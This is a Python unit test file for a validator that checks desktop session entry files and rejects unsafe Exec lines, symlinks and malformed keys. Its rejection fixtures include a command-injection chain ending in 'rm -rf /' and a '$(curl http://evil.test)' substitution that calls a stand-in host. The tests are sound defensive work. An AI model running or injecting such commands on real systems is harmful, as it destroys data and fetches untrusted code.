"""Offline unit tests for user-level session entry metadata validation.

No login manager, display manager, compositor, Qt application or real Linux
Mint session is started here. Only local temporary files are inspected.
"""
import contextlib
import io
import os
from pathlib import Path
import sys
import tempfile
import unittest

from canopy_features.installer.session_entry_validation import (
    MAX_ENTRY_BYTES,
    SessionEntryError,
    main,
    scan_session_entries,
    validate_session_entry,
)

try:  # direct execution: tests/ is sys.path[0], tests is not importable
    from tests.test_c100_subprocess_bounds import run_required
except ImportError:  # pragma: no cover - only the direct-script path
    from test_c100_subprocess_bounds import run_required

# Measured per site over three runs of this module at this tip (2026-12-04,
# loaded host): the slowest child took 2.01 s, the median child
# 1.14 s.  The bound is six times the median, never less than twice the
# slowest observation, rounded up to a 30 s multiple; the per-site table is
# pinned in tests/test_c100_subprocess_bounds.py (MEASUREMENTS).
CHILD_TIMEOUT_SECONDS = 30

ROOT = Path(__file__).resolve().parents[1]
MODULE = "canopy_features.installer.session_entry_validation"


class SessionEntryValidationTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.dir = Path(self.temp.name)
        self.binary = self.dir / "canopy-session"
        self.binary.write_bytes(b"#!/bin/sh\nexit 0\n")
        self.binary.chmod(0o700)
        self.entry = self.dir / "canopy-classic.desktop"
        self.write_entry(self.valid_text())

    def valid_text(self):
        return (
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=Canopy Classic\n"
            "Comment=Canopy Classic session\n"
            f"Exec={self.binary}\n"
            "Icon=canopy-classic\n"
        )

    def write_entry(self, text):
        self.entry.write_text(text, encoding="utf-8")
        return self.entry

    def replace_exec(self, value):
        return self.valid_text().replace(
            f"Exec={self.binary}", f"Exec={value}"
        )

    def reject(self, text, pattern):
        self.write_entry(text)
        with self.assertRaisesRegex(SessionEntryError, pattern):
            validate_session_entry(self.entry)

    def test_valid_session_entry_accepted(self):
        result = validate_session_entry(self.entry)
        self.assertEqual(result.name, "Canopy Classic")
        self.assertEqual(result.comment, "Canopy Classic session")
        self.assertEqual(result.icon, "canopy-classic")
        self.assertEqual(result.exec_path, self.binary)

    @unittest.skipIf(os.name == "nt", "POSIX script execution")
    def test_binary_is_never_executed(self):
        marker = self.dir / "EXECUTED"
        self.binary.write_text(f"#!/bin/sh\ntouch {marker}\n", encoding="utf-8")
        self.binary.chmod(0o700)
        validate_session_entry(self.entry)
        self.assertFalse(marker.exists())

    def test_unsafe_exec_shell_chain_rejected(self):
        self.reject(
            self.replace_exec(f"{self.binary}; rm -rf /"),
            "shell-unsafe",
        )

    # One row per former sibling method; the label is that method's name.
    RELATIVE_EXEC_ROWS_CASES = (
        # label, pattern, value
        ('test_unsafe_exec_shell_invocation_rejected', 'shell-unsafe', '/bin/sh -c payload'),
        ('test_unsafe_exec_substitution_rejected', 'shell-unsafe', '$(curl http://evil.test)'),
        ('test_relative_exec_rejected', 'absolute path', 'canopy-session'),
    )

    def test_relative_exec_rows(self):
        for label, pattern, value in self.RELATIVE_EXEC_ROWS_CASES:
            with self.subTest(label):
                # The fixture is per-row: setUp() is what a method
                # used to get from unittest, and the row mutates it.
                self.setUp()
                self.reject(self.replace_exec(value), pattern)

    def test_unsafe_exec_field_code_rejected(self):
        self.reject(self.replace_exec(f"{self.binary} %f"), "shell-unsafe")

    def test_exec_parent_traversal_rejected(self):
        self.reject(
            self.replace_exec(f"{self.dir}/../canopy-session"),
            "cannot contain '\\.\\.'",
        )

    def test_missing_session_binary_rejected(self):
        self.reject(
            self.replace_exec(self.dir / "absent-session"),
            "session binary is missing",
        )

    @unittest.skipIf(os.name == "nt", "POSIX executable-bit semantics")
    def test_non_executable_binary_rejected(self):
        self.binary.chmod(0o644)
        with self.assertRaisesRegex(SessionEntryError, "not executable"):
            validate_session_entry(self.entry)

    def test_symlinked_entry_rejected(self):
        link = self.dir / "link.desktop"
        try:
            link.symlink_to(self.entry)
        except (OSError, NotImplementedError):
            self.skipTest("symlink creation unavailable on this host")
        with self.assertRaisesRegex(SessionEntryError, "regular local file"):
            validate_session_entry(link)

    def test_symlinked_binary_rejected(self):
        real = self.dir / "real-session"
        real.write_bytes(b"#!/bin/sh\n")
        real.chmod(0o700)
        try:
            self.binary.unlink()
            self.binary.symlink_to(real)
        except (OSError, NotImplementedError):
            self.skipTest("symlink creation unavailable on this host")
        with self.assertRaisesRegex(SessionEntryError, "cannot be a symlink"):
            validate_session_entry(self.entry)

    def test_symlinked_exec_parent_directory_rejected(self):
        # A non-symlink binary reached through a symlinked parent directory can
        # resolve outside the user's tree; it must fail closed like a linked
        # binary, otherwise an entry can name an arbitrary system executable.
        real_dir = self.dir / "real-bin"
        real_dir.mkdir()
        binary = real_dir / "canopy-session"
        binary.write_bytes(b"#!/bin/sh\nexit 0\n")
        binary.chmod(0o700)
        link = self.dir / "linked-bin"
        try:
            link.symlink_to(real_dir, target_is_directory=True)
        except (OSError, NotImplementedError):
            self.skipTest("symlink creation unavailable on this host")
        self.write_entry(self.replace_exec(link / "canopy-session"))
        with self.assertRaisesRegex(SessionEntryError, "symlink"):
            validate_session_entry(self.entry)

    # One row per former sibling method; the label is that method's name.
    UNKNOWN_KEY_ROWS_CASES = (
        # label, pattern, v1
        ('test_unknown_key_rejected', 'unsupported key', 'X-GNOME-Autostart=true\n'),
        ('test_duplicate_key_rejected', 'duplicate key', 'Name=Other\n'),
        ('test_unsupported_group_rejected', 'unsupported group', '[Desktop Action Extra]\nExec=x\n'),
    )

    def test_unknown_key_rows(self):
        for label, pattern, v1 in self.UNKNOWN_KEY_ROWS_CASES:
            with self.subTest(label):
                # The fixture is per-row: setUp() is what a method
                # used to get from unittest, and the row mutates it.
                self.setUp()
                self.reject(self.valid_text() + v1, pattern)

    def test_missing_required_key_rejected(self):
        text = self.valid_text().replace("Name=Canopy Classic\n", "")
        self.reject(text, "missing required key")

    # One row per former sibling method; the label is that method's name.
    WRONG_TYPE_ROWS_CASES = (
        # label, pattern, v1, v2
        ('test_wrong_type_rejected', 'unsupported session entry Type', 'Type=Application', 'Type=Compositor'),
        ('test_control_char_in_name_rejected', 'clean string', 'Name=Canopy Classic', 'Name=Canopy\x01Classic'),
    )

    def test_wrong_type_rows(self):
        for label, pattern, v1, v2 in self.WRONG_TYPE_ROWS_CASES:
            with self.subTest(label):
                # The fixture is per-row: setUp() is what a method
                # used to get from unittest, and the row mutates it.
                self.setUp()
                self.reject(self.valid_text().replace(v1, v2), pattern)

    def test_oversize_entry_rejected(self):
        self.entry.write_bytes(b" " * (MAX_ENTRY_BYTES + 1))
        with self.assertRaisesRegex(SessionEntryError, "exceeds 16 KiB"):
            validate_session_entry(self.entry)

    def test_comments_and_blank_lines_ignored(self):
        text = "# a comment\n\n" + self.valid_text() + "\n# trailing\n"
        self.write_entry(text)
        self.assertEqual(validate_session_entry(self.entry).name, "Canopy Classic")

    def test_scan_reports_problems_and_keeps_valid_entries(self):
        bad = self.dir / "broken.desktop"
        bad.write_text(self.replace_exec(self.dir / "absent-session"),
                       encoding="utf-8")
        scan = scan_session_entries(self.dir)
        self.assertEqual(scan.checked_files, 2)
        self.assertEqual(len(scan.entries), 1)
        self.assertEqual(scan.entries[0].name, "Canopy Classic")
        self.assertEqual(len(scan.problems), 1)
        self.assertEqual(scan.problems[0].location, "broken.desktop")
        self.assertIn("missing", scan.problems[0].reason)

    def test_scan_bounds_file_count(self):
        for index in range(33):
            (self.dir / f"extra-{index:02d}.desktop").write_text(
                self.valid_text(), encoding="utf-8"
            )
        with self.assertRaisesRegex(SessionEntryError, "exceeds 32 files"):
            scan_session_entries(self.dir)

    def test_cli_pass_and_fail(self):
        good = run_required(
            [sys.executable, "-m", MODULE, str(self.entry)],
            CHILD_TIMEOUT_SECONDS, label="session_entry_validation pass case",
            cwd=str(ROOT),
        )
        self.assertEqual(good.returncode, 0, good.stderr)
        self.assertIn("SESSION_ENTRY_PASS", good.stdout)
        bad_entry = self.write_entry(
            self.replace_exec(self.dir / "absent-session")
        )
        bad = run_required(
            [sys.executable, "-m", MODULE, str(bad_entry)],
            CHILD_TIMEOUT_SECONDS, label="session_entry_validation fail case",
            cwd=str(ROOT),
        )
        self.assertEqual(bad.returncode, 1)
        self.assertIn("SESSION_ENTRY_FAIL", bad.stderr)


class HostileEntryLabelTests(unittest.TestCase):
    """Wrong-type entry-location labels must fail closed, never raise raw TypeError.

    Entry locations are caller-supplied metadata: a hostile caller can pass a
    non-string container, number, bool, bytes or a PathLike whose ``__fspath__``
    returns a non-string. All of them must produce ``SessionEntryError`` rather
    than leaking a built-in exception from ``Path()``.
    """

    WRONG_TYPES = (
        (None,),
        (7,),
        (True,),
        (["session.desktop"],),
        ({"entry": "session.desktop"},),
        (b"session.desktop",),
    )

    def test_wrong_type_entry_path_fails_closed(self):
        for (value,) in self.WRONG_TYPES:
            with self.subTest(value=repr(value)):
                with self.assertRaises(SessionEntryError):
                    validate_session_entry(value)

    def test_wrong_type_scan_directory_fails_closed(self):
        for (value,) in self.WRONG_TYPES:
            with self.subTest(value=repr(value)):
                with self.assertRaises(SessionEntryError):
                    scan_session_entries(value)

    def test_pathlike_with_non_string_fspath_fails_closed(self):
        class BadPathLike:
            def __fspath__(self):
                return 7

        class BytesPathLike:
            def __fspath__(self):
                return b"session.desktop"

        for value in (BadPathLike(), BytesPathLike()):
            with self.subTest(value=type(value).__name__):
                with self.assertRaises(SessionEntryError):
                    validate_session_entry(value)
                with self.assertRaises(SessionEntryError):
                    scan_session_entries(value)

    def test_cli_wrong_type_entry_label_fails_closed(self):
        out, err = io.StringIO(), io.StringIO()
        for value in (None, 7, ["session.desktop"]):
            with self.subTest(value=repr(value)):
                with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                    result = main([value])
                self.assertEqual(result, 1)
                self.assertIn("SESSION_ENTRY_FAIL", err.getvalue())


if __name__ == "__main__":
    unittest.main()
